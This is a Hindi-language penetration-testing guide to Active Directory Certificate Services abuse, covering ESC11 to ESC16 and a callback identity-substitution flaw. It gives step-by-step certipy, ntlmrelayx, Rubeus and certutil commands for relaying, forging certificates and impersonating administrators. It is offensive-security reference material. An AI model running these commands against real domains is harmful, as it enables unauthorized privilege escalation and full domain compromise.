यदि CA सर्वर को `IF_ENFORCEENCRYPTICERTREQUEST` के साथ कॉन्फ़िगर नहीं किया गया है, तो RPC सेवा के ज़रिए बिना हस्ताक्षर किए NTLM रिले हमले किए जा सकते हैं। [यहाँ संदर्भ देखें](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)।<sup>[[10]](#references)</sup>

आप यह पता लगाने के लिए `certipy` का उपयोग कर सकते हैं कि `Enforce Encryption for Requests` अक्षम है या नहीं; certipy `ESC11` की कमज़ोरियाँ दिखाएगा।

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>दुरुपयोग परिदृश्य

आपको एक रिले सर्वर सेट अप करना होगा:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

ध्यान दें: डोमेन कंट्रोलर के लिए, हमें DomainController में `-template` निर्दिष्ट करना होगा।

या [impacket के sploutchy वाले फ़ोर्क](https://github.com/sploutchy/impacket) का उपयोग करें:

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>YubiHSM के साथ ADCS CA तक शेल पहुँच - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>व्याख्या

व्यवस्थापक प्रमाणपत्र प्राधिकरण को "Yubico YubiHSM2" जैसे किसी बाहरी डिवाइस पर प्रमाणपत्र कुंजी संग्रहीत करने के लिए सेट अप कर सकते हैं।

यदि USB डिवाइस CA सर्वर से USB पोर्ट के ज़रिए जुड़ा है, या CA सर्वर वर्चुअल मशीन होने की स्थिति में USB डिवाइस सर्वर से जुड़ा है, तो YubiHSM में कुंजियाँ बनाने और उनका उपयोग करने के लिए Key Storage Provider को एक प्रमाणीकरण कुंजी (जिसे कभी-कभी "पासवर्ड" कहा जाता है) की आवश्यकता होती है।

यह कुंजी/पासवर्ड रजिस्ट्री में सादे टेक्स्ट में `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword` के अंतर्गत संग्रहीत होता है।

संदर्भ [यहाँ](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm) में।<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>दुरुपयोग परिदृश्य

यदि CA की निजी कुंजी किसी भौतिक USB डिवाइस पर संग्रहीत है, तो शेल पहुँच मिलने पर कुंजी को पुनः प्राप्त करना संभव है।

सबसे पहले, आपको CA प्रमाणपत्र (यह सार्वजनिक है) प्राप्त करना होगा, फिर:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

अंत में, CA प्रमाणपत्र और उसकी निजी कुंजी का उपयोग करके कोई भी नया प्रमाणपत्र जाली बनाने के लिए certutil `-sign` कमांड का उपयोग करें।

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>OID समूह लिंक का दुरुपयोग - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>व्याख्या

`msPKI-Certificate-Policy` एट्रिब्यूट प्रमाणपत्र टेम्पलेट में जारीकरण नीति जोड़ने की अनुमति देता है। जारीकरण नीतियों के लिए ज़िम्मेदार `msPKI-Enterprise-Oid` ऑब्जेक्ट PKI OID कंटेनर के Configuration Naming Context (CN=OID,CN=Public Key Services,CN=Services) में खोजे जा सकते हैं। इस ऑब्जेक्ट के `msDS-OIDToGroupLink` एट्रिब्यूट का उपयोग करके किसी नीति को AD समूह से लिंक किया जा सकता है, जिससे सिस्टम प्रमाणपत्र प्रस्तुत करने वाले उपयोगकर्ता को ऐसे अधिकृत कर सकता है, मानो वह उस समूह का सदस्य हो। [यहाँ संदर्भ देखें](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53)।<sup>[[12]](#references)</sup>

दूसरे शब्दों में, जब किसी उपयोगकर्ता को प्रमाणपत्र नामांकित करने की अनुमति हो और प्रमाणपत्र किसी OID समूह से लिंक हो, तो उपयोगकर्ता इस समूह के विशेषाधिकार प्राप्त कर सकता है।

OIDToGroupLink खोजने के लिए [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) का उपयोग करें:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>दुरुपयोग परिदृश्य

उपयोगकर्ता की अनुमति खोजने के लिए `certipy find` या `Certify.exe find /showAllPermissions` का उपयोग किया जा सकता है।

यदि `John` को `VulnerableTemplate` नामांकन की अनुमति है, तो उपयोगकर्ता `VulnerableGroup` समूह के विशेषाधिकार प्राप्त कर सकता है।

उसे बस टेम्पलेट निर्दिष्ट करना होगा; उसे OIDToGroupLink अधिकारों वाला प्रमाणपत्र मिल जाएगा।

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>स्पष्ट प्रमाणपत्र मैपिंग का दुरुपयोग — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>व्याख्या

https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping पर दिया गया विवरण उल्लेखनीय रूप से व्यापक है। नीचे मूल पाठ का उद्धरण दिया गया है।<sup>[[14]](#references)</sup>

ESC14 उन कमजोरियों से संबंधित है जो "कमज़ोर स्पष्ट प्रमाणपत्र मैपिंग" से उत्पन्न होती हैं। इनका मुख्य कारण Active Directory उपयोगकर्ता या कंप्यूटर खातों पर `altSecurityIdentities` विशेषता का दुरुपयोग या असुरक्षित कॉन्फ़िगरेशन है। यह बहु-मूल्य विशेषता प्रशासकों को प्रमाणीकरण के उद्देश्य से X.509 प्रमाणपत्रों को किसी AD खाते के साथ मैन्युअल रूप से संबद्ध करने देती है। जब ये स्पष्ट मैपिंग निर्धारित की जाती हैं, तो वे डिफ़ॉल्ट प्रमाणपत्र मैपिंग तर्क को बदल सकती हैं। यह तर्क आम तौर पर प्रमाणपत्र के SAN में मौजूद UPN या DNS नामों, अथवा `szOID_NTDS_CA_SECURITY_EXT` सुरक्षा एक्सटेंशन में एम्बेड SID पर निर्भर करता है।

"कमज़ोर" मैपिंग तब होती है जब किसी प्रमाणपत्र की पहचान के लिए `altSecurityIdentities` विशेषता में इस्तेमाल किया गया स्ट्रिंग मान बहुत व्यापक हो, आसानी से अनुमान लगाया जा सके, गैर-अद्वितीय प्रमाणपत्र फ़ील्ड पर निर्भर हो, या ऐसे प्रमाणपत्र घटकों का उपयोग करे जिनकी आसानी से जालसाज़ी की जा सकती है। यदि कोई हमलावर ऐसा प्रमाणपत्र प्राप्त कर सकता है या बना सकता है जिसके गुण किसी विशेषाधिकार प्राप्त खाते के लिए इस तरह परिभाषित कमज़ोर स्पष्ट मैपिंग से मेल खाते हों, तो वह उस प्रमाणपत्र का उपयोग करके उस खाते के रूप में प्रमाणित हो सकता है और उसका प्रतिरूपण कर सकता है।

संभावित रूप से कमज़ोर `altSecurityIdentities` मैपिंग स्ट्रिंग के उदाहरण:

- केवल सामान्य Subject Common Name (CN) के आधार पर मैपिंग: जैसे, `X509:<S>CN=SomeUser`। हमलावर किसी कम सुरक्षित स्रोत से इस CN वाला प्रमाणपत्र प्राप्त कर सकता है।
- विशिष्ट सीरियल नंबर या विषय कुंजी पहचानकर्ता जैसी अतिरिक्त योग्यता के बिना अत्यधिक सामान्य Issuer Distinguished Names (DNs) या Subject DNs का उपयोग: जैसे, `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`।
- अन्य अनुमानित पैटर्न या गैर-क्रिप्टोग्राफ़िक पहचानकर्ताओं का उपयोग करना, जिन्हें हमलावर ऐसे प्रमाणपत्र में पूरा कर सकता है जिसे वह वैध रूप से प्राप्त कर सके या जालसाज़ी करके बना सके (यदि उसने CA से छेड़छाड़ की हो या ESC1 की तरह कोई कमज़ोर टेम्पलेट ढूँढ़ लिया हो)।

`altSecurityIdentities` विशेषता मैपिंग के विभिन्न फ़ॉर्मैट का समर्थन करती है, जैसे:

- `X509:<I>IssuerDN<S>SubjectDN` (पूर्ण Issuer और Subject DN के आधार पर मैप करता है)
- `X509:<SKI>SubjectKeyIdentifier` (प्रमाणपत्र के Subject Key Identifier एक्सटेंशन मान के आधार पर मैप करता है)
- `X509:<SR>SerialNumberBackedByIssuerDN` (सीरियल नंबर के आधार पर मैप करता है, जिसे अप्रत्यक्ष रूप से Issuer DN से योग्य बनाया जाता है) - यह मानक फ़ॉर्मैट नहीं है; आम तौर पर यह `<I>IssuerDN<SR>SerialNumber` होता है।
- `X509:<RFC822>EmailAddress` (SAN से RFC822 नाम, आम तौर पर ईमेल पता, के आधार पर मैप करता है)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (प्रमाणपत्र की कच्ची सार्वजनिक कुंजी के SHA1 हैश के आधार पर मैप करता है - आम तौर पर मज़बूत)

इन मैपिंग की सुरक्षा, मैपिंग में मौजूद पहचानकर्ताओं पर निर्भर करती है। Microsoft ईमेल या विषय के नामों पर आधारित मैपिंग को, `X509:<RFC822>` सहित, **कमज़ोर** मानता है। Full Enforcement मोड में, मज़बूत मैपिंग के बिना प्रमाणपत्र अस्वीकार कर दिया जाता है; सितंबर 2025 के Windows सुरक्षा अपडेट ने Compatibility मोड में लौटने का विकल्प हटा दिया। इसलिए, केवल कमज़ोर मैपिंग अब पहचान की नकल करने का विश्वसनीय तरीका नहीं है। कमज़ोर मैपिंग की स्थिति का आकलन करने से पहले डोमेन नियंत्रक का वास्तविक पैच स्तर और प्रमाणपत्र-मैपिंग व्यवहार जाँचें। `altSecurityIdentities` पर लिखने की अनुमति एक अलग सुराग है: उपयुक्त विश्वसनीय प्रमाणपत्र वाला हमलावर प्रभावी अनुमतियों और प्रमाणपत्र सत्यापन के अधीन, **मज़बूत** स्पष्ट मैपिंग जोड़ सकता है। [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) और [ESC14 के शोध](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/) देखें।

प्रमाणपत्र प्रमाणीकरण की विफलताओं की भी जाँच आवश्यक है: अक्षम लक्ष्य खाता या समय-सीमा समाप्त पासवर्ड लॉगिन रोक सकता है, भले ही प्रमाणपत्र स्वयं मान्य हो।

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>दुरुपयोग परिदृश्य

ESC14, Active Directory (AD) में **स्पष्ट प्रमाणपत्र मैपिंग** को निशाना बनाता है, विशेष रूप से `altSecurityIdentities` एट्रिब्यूट को। यदि यह एट्रिब्यूट सेट है (डिज़ाइन के अनुसार या गलत कॉन्फ़िगरेशन के कारण), तो हमलावर मैपिंग से मेल खाने वाले प्रमाणपत्र प्रस्तुत करके खातों की पहचान की नकल कर सकते हैं।

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>परिदृश्य A: हमलावर को `altSecurityIdentities` पर लिखने की अनुमति है

 **पूर्वशर्त**: हमलावर के पास लक्ष्य खाते के `altSecurityIdentities` एट्रिब्यूट पर लिखने की अनुमति है, या लक्ष्य AD ऑब्जेक्ट पर निम्नलिखित में से कोई अनुमति देकर यह अनुमति प्रदान करने का अधिकार है:  
- प्रॉपर्टी `altSecurityIdentities` लिखने की अनुमति  
- प्रॉपर्टी `Public-Information` लिखने की अनुमति  
- सभी प्रॉपर्टी लिखने की अनुमति  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- स्वामी*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>परिदृश्य B: लक्ष्य में X509RFC822 (ईमेल) के ज़रिए कमज़ोर मैपिंग है

- **ऐतिहासिक/सशर्त पूर्वशर्त**: लक्ष्य के `altSecurityIdentities` में कमज़ोर X509RFC822 मैपिंग है, हमलावर किसी नामांकनकर्ता का `mail` एट्रिब्यूट संपादित कर सकता है, और एक उपयुक्त टेम्पलेट उस ईमेल को क्लाइंट-प्रमाणीकरण प्रमाणपत्र में शामिल करता है, जिसमें कोई विरोधी SID बाइंडिंग नहीं होती। प्रमाणीकरण के लिए ऐसे परिवेश की भी आवश्यकता है जो अब भी कमज़ोर मैपिंग स्वीकार करता हो; Full Enforcement केवल कमज़ोर प्रमाणपत्र मैपिंग को अस्वीकार करता है। केवल `mail` एट्रिब्यूट पर लिखने की अनुमति होना महज़ एक सुराग है।
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>परिदृश्य C: लक्ष्य में X509IssuerSubject मैपिंग है

- **पूर्वशर्त**: लक्ष्य के `altSecurityIdentities` में कमज़ोर X509IssuerSubject स्पष्ट मैपिंग है। हमलावर पीड़ित प्रिंसिपल पर `cn` या `dNSHostName` एट्रिब्यूट को इस तरह सेट कर सकता है कि वह लक्ष्य की X509IssuerSubject मैपिंग के विषय से मेल खाए। इसके बाद, हमलावर पीड़ित के रूप में प्रमाणपत्र का नामांकन कर सकता है और उस प्रमाणपत्र का उपयोग लक्ष्य के रूप में प्रमाणीकरण के लिए कर सकता है।
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>परिदृश्य D: लक्ष्य में X509SubjectOnly मैपिंग है

- **पूर्वशर्त**: लक्ष्य के `altSecurityIdentities` में X509SubjectOnly की एक कमज़ोर स्पष्ट मैपिंग है। हमलावर पीड़ित प्रिंसिपल की `cn` या `dNSHostName` विशेषता को लक्ष्य की X509SubjectOnly मैपिंग के विषय से मेल खाने के लिए सेट कर सकता है। इसके बाद, हमलावर पीड़ित के रूप में प्रमाणपत्र नामांकित कर सकता है और लक्ष्य के रूप में प्रमाणित होने के लिए इस प्रमाणपत्र का उपयोग कर सकता है।
### <span class="translation-source-anchor" id="concrete-operations"></span>ठोस कार्रवाइयाँ
#### <span class="translation-source-anchor" id="scenario-a"></span>परिदृश्य A

प्रमाणपत्र टेम्पलेट `Machine` का प्रमाणपत्र अनुरोध करें

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 प्रमाणपत्र सहेजें और रूपांतरित करें

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 प्रमाणित हों (प्रमाणपत्र का उपयोग करके)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

सफ़ाई करें (वैकल्पिक)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

विभिन्न आक्रमण परिदृश्यों में अधिक विशिष्ट आक्रमण विधियों के लिए, कृपया यह देखें: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0)।<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu एप्लिकेशन नीतियाँ (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>व्याख्या

[मूल ESC15 शोध](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) बताता है कि V1 टेम्पलेट के अनुरोध में दी गई एप्लिकेशन नीतियाँ विस्तारित कुंजी उपयोग को कैसे बदल सकती हैं, किसी **पैच न किया गया जारीकर्ता CA**।<sup>[[15]](#references)</sup> एक उम्मीदवार के लिए प्रकाशित और नामांकन योग्य टेम्पलेट भी आवश्यक है, जो आवश्यक विषय/अनुरोध गुणों की अनुमति देता हो और जिसमें अनुमोदन या हस्ताक्षर की कोई अवरोधक शर्त न हो। केवल नामांकन अधिकार होना शोषण की पुष्टि नहीं करता। प्रमाणपत्र अनुरोध एजेंट का उपयोग उपयुक्त दूसरे टेम्पलेट और नामांकन-एजेंट प्रतिबंधों पर भी निर्भर हो सकता है; इस पथ का दावा करने से पहले CA की पैच स्थिति और जारीकरण परिणाम की पुष्टि करें।

### <span class="translation-source-anchor" id="abuse-7"></span>दुरुपयोग

[Certipy के विशेषाधिकार-वृद्धि दस्तावेज़](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) में उपयोग के अधिक विस्तृत उदाहरण हैं।<sup>[[14]](#references)</sup>


यदि CA अद्यतन-रहित है, तो Certipy का `find` कमांड उन V1 टेम्पलेटों की पहचान करने में मदद कर सकता है जो संभावित रूप से ESC15 के प्रति संवेदनशील हैं।

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>परिदृश्य A: Schannel के ज़रिए सीधा प्रतिरूपण

**चरण 1: "Client Authentication" एप्लिकेशन नीति और लक्ष्य UPN डालकर प्रमाणपत्र का अनुरोध करें।** हमलावर `attacker@corp.local`, "WebServer" V1 टेम्पलेट (जो नामांकनकर्ता द्वारा विषय देने की अनुमति देता है) का उपयोग करके `administrator@corp.local` को निशाना बनाता है।

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: असुरक्षित V1 टेम्पलेट, जिसमें "Enrollee supplies subject" की अनुमति है।
- `-application-policies 'Client Authentication'`: CSR के Application Policies एक्सटेंशन में OID `1.3.6.1.5.5.7.3.2` जोड़ता है।
- `-upn 'administrator@corp.local'`: प्रतिरूपण के लिए SAN में UPN सेट करता है।

**चरण 2: प्राप्त प्रमाणपत्र का उपयोग करके Schannel (LDAPS) के ज़रिए प्रमाणित हों।**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>परिदृश्य B: एनरोलमेंट एजेंट के दुरुपयोग के ज़रिए PKINIT/Kerberos प्रतिरूपण

**चरण 1: V1 टेम्पलेट से एक प्रमाणपत्र का अनुरोध करें (जिसमें "Enrollee supplies subject" हो), और "Certificate Request Agent" Application Policy जोड़ें।** यह प्रमाणपत्र हमलावर (`attacker@corp.local`) को एनरोलमेंट एजेंट बनने के लिए है। यहाँ हमलावर की अपनी पहचान के लिए कोई UPN निर्दिष्ट नहीं किया गया है, क्योंकि लक्ष्य एजेंट की क्षमता प्राप्त करना है।

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: OID `1.3.6.1.4.1.311.20.2.1` जोड़ता है।

**चरण 2: लक्ष्य विशेषाधिकार-प्राप्त उपयोगकर्ता की ओर से प्रमाणपत्र का अनुरोध करने के लिए "agent" प्रमाणपत्र का उपयोग करें।** यह ESC3 जैसा चरण है, जिसमें चरण 1 के प्रमाणपत्र को एजेंट प्रमाणपत्र के रूप में उपयोग किया जाता है।

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**चरण 3: "on-behalf-of" प्रमाणपत्र का उपयोग करके विशेषाधिकार-प्राप्त उपयोगकर्ता के रूप में प्रमाणित करें।**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>CA पर सुरक्षा एक्सटेंशन अक्षम (वैश्विक रूप से)—ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>व्याख्या

**ESC16 (szOID_NTDS_CA_SECURITY_EXT एक्सटेंशन के अभाव से विशेषाधिकारों में वृद्धि)** CA-व्यापी स्तर पर **szOID_NTDS_CA_SECURITY_EXT** SID एक्सटेंशन को दबाने का वर्णन करता है। यह कॉन्फ़िगरेशन का संकेतक है, इस बात का प्रमाण नहीं कि कोई प्रमाणपत्र किसी अन्य खाते के रूप में प्रमाणित हो सकता है। प्रतिरूपण के लिए संबंधित खाते के एट्रिब्यूट या मैपिंग पर नियंत्रण, प्रमाणपत्र प्राप्त करने योग्य क्लाइंट-प्रमाणीकरण टेम्पलेट और वास्तविक डोमेन कंट्रोलर या सेवा द्वारा स्वीकार किया जाने वाला प्रमाणपत्र-मैपिंग पथ भी आवश्यक है। पूर्ण प्रवर्तन मोड में पैच किया गया KDC, SID एक्सटेंशन के बिना प्रमाणपत्रों को अस्वीकार करता है, जब तक कि उनके पास कोई अन्य मज़बूत मैपिंग न हो; नीचे दी गई केवल-UPN Kerberos प्रक्रिया पुराने या संगतता-मोड वाले KDC पर लागू होती है, जो अब भी कमज़ोर मैपिंग स्वीकार करते हैं। [Microsoft की प्रमाणपत्र मैपिंग और प्रवर्तन संबंधी मार्गदर्शिका](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) देखें।

विस्तृत सिद्धांत के बारे में अधिक जानने के लिए आप इस लेख का भी संदर्भ ले सकते हैं:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>दुरुपयोग

नीचे दिया गया केवल-UPN Kerberos का ऐतिहासिक उदाहरण [Certipy के ESC16 दस्तावेज़](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally) पर आधारित है। इसके लिए ऐसे KDC की आवश्यकता है जो परिणामी कमज़ोर मैपिंग अब भी स्वीकार करता हो; 9 सितंबर, 2025 के Windows सुरक्षा अपडेट के बाद `StrongCertificateBindingEnforcement=1` समर्थित ओवरराइड नहीं रहा।<sup>[[14]](#references)</sup>

यह पता लगाने के लिए कि Active Directory Certificate Services (AD CS) परिवेश **ESC16** के प्रति असुरक्षित है या नहीं

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**चरण 1: पीड़ित खाते का प्रारंभिक UPN पढ़ें (वैकल्पिक—पुनर्स्थापना के लिए)।**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**चरण 2: पीड़ित खाते का UPN बदलकर लक्ष्य व्यवस्थापक का `sAMAccountName` करें।**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**चरण 3: (यदि आवश्यक हो) "victim" खाते के क्रेडेंशियल प्राप्त करें (उदाहरण के लिए, Shadow Credentials के ज़रिए)।**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**चरण 4: ESC16-कॉन्फ़िगर किए गए CA पर ऐसे क्लाइंट-प्रमाणीकरण टेम्पलेट (उदाहरण के लिए, "User") से "victim" उपयोगकर्ता के रूप में प्रमाणपत्र का अनुरोध करें, जिसमें खाता एनरोल कर सकता हो।** CA जारी किए गए प्रमाणपत्र से SID सुरक्षा एक्सटेंशन हटा देता है, लेकिन केवल इससे उपयोगी प्रमाणीकरण मैपिंग स्थापित नहीं होती। Kerberos क्रेडेंशियल कैश पर्यावरण चर सेट करें (शेल कमांड):

```bash
export KRB5CCNAME=victim.ccache
```

फिर प्रमाणपत्र का अनुरोध करें:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**चरण 5: “victim” खाते का UPN वापस बदलें।**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**चरण 6: ऐसे पुराने या संगतता-मोड वाले KDC पर, जो इस कमज़ोर मैपिंग को स्वीकार करता है, लक्षित एडमिनिस्ट्रेटर के रूप में प्रमाणित करें।**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>दुष्ट LDAP/LSA चेज़ कॉलबैक पहचान प्रतिस्थापन (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>व्याख्या

**Certighost** एक **AD CS नामांकन चेज़ / कॉलबैक पथ** का दुरुपयोग करता है, जिसमें CA जारी किए गए प्रमाणपत्र में रखी जाने वाली पहचान तय करने के लिए अनुरोधकर्ता द्वारा दिए गए अनुरोध-एट्रिब्यूट पर भरोसा करता है। सार्वजनिक PoC में, तैयार किए गए अनुरोध में ये शामिल होते हैं:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: हमलावर-नियंत्रित होस्ट/IP, जिससे CA संपर्क करेगा
- **`rmd`**: प्रतिरूपित किए जाने वाले **लक्षित डोमेन कंट्रोलर का DNS नाम**

यदि CA उस चेज़ का अनुसरण करता है, तो वह **SMB/LSA (`445`)** और **LDAP (`389`)** के ज़रिए हमलावर से कनेक्ट करेगा। हमलावर एक **वास्तविक मशीन खाते** का उपयोग करता है (जो आम तौर पर डिफ़ॉल्ट **`ms-DS-MachineAccountQuota`** के ज़रिए बनाया जाता है), ताकि कॉलबैक सत्र एक मान्य डोमेन प्रिंसिपल के रूप में प्रमाणित हो; लेकिन दुष्ट सेवाएँ इसके बजाय **लक्षित DC** के पहचान एट्रिब्यूट लौटाती हैं:

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

यदि CA **लौटाई गई पहचान को प्रमाणित कॉलबैक प्रिंसिपल से क्रिप्टोग्राफ़िक रूप से नहीं बाँधता**, तो वह **डोमेन कंट्रोलर** के लिए प्रमाणपत्र जारी कर सकता है, भले ही सत्र हमलावर-नियंत्रित मशीन खाते के रूप में प्रमाणित हुआ हो। इससे यह बग अवधारणात्मक रूप से **Certifried** से अलग हो जाता है: `dNSHostName` जैसे AD एट्रिब्यूट दोबारा लिखने के बजाय, हमलावर **CA कॉलबैक समाधान के दौरान पहचान डेटा बदल देता है**।<sup>[[2]](#references)</sup>

**उपयोगी पूर्वशर्तें:**

- कम विशेषाधिकार वाले **डोमेन क्रेडेंशियल**
- **कंप्यूटर खाता बनाने या फिर से इस्तेमाल करने** की क्षमता
- हमलावर-नियंत्रित **पोर्ट `389` और `445`** तक **CA** से नेटवर्क पहुँच
